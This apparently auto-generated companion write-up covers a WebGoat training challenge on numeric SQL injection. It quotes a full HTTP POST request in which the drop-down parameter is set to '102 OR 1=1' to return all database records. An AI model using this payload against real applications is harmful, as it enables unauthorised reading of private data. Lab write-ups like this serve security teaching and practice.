# challenge12

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8C3A870B64F38DA0`
> Repository: mzet-/ctf-writeups
> Original path: hacking-lab.com/webgoat/challenge12.md
> Source: https://github.com/mzet-/ctf-writeups/blob/064909ec5c7f2efd92b7d3a78744dddf7d91b8af/hacking-lab.com/webgoat/challenge12.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

This time integer data type is supplied to sql query via drop down menu.

## Concept

This time integer data type is supplied to sql query via drop down menu.

## Objective

Reproduce the documented solution for challenge12 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation:

## Phases

### exploitation: Exploitation:

Modified request in ZAP that exploits this vulnerability: It retrieves all DB records.

Documented artifact:
POST http://webgoat.hacking-lab.com/attack?Screen=77&menu=1100 HTTP/1.1
Proxy-Connection: keep-alive
Content-Length: 33
Cache-Control: max-age=0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8
Origin: http://webgoat.hacking-lab.com
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Ubuntu Chromium/39.0.2171.65 Chrome/39.0.2171.65 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Referer: http://webgoat.hacking-lab.com/attack?Screen=77&menu=1100
Accept-Language: en-US,en;q=0.8
Cookie: JSESSIONID=DD06788BDCB1B5813FA6CDC51452FF6E
Cookie: $Version=0; JSESSIONID=A93334E44AE5E96915FD28AA47049A61; $Path=/
Host: webgoat.hacking-lab.com
Cookie: $Version=0; JSESSIONID=A93334E44AE5E96915FD28AA47049A61; $Path=/

station=102+OR+1%3D1&SUBMIT=Go%21

## Source

- Repository: `mzet-/ctf-writeups`
- Path: `hacking-lab.com/webgoat/challenge12.md`
- Commit: `064909ec5c7f2efd92b7d3a78744dddf7d91b8af`
- URL: https://github.com/mzet-/ctf-writeups/blob/064909ec5c7f2efd92b7d3a78744dddf7d91b8af/hacking-lab.com/webgoat/challenge12.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
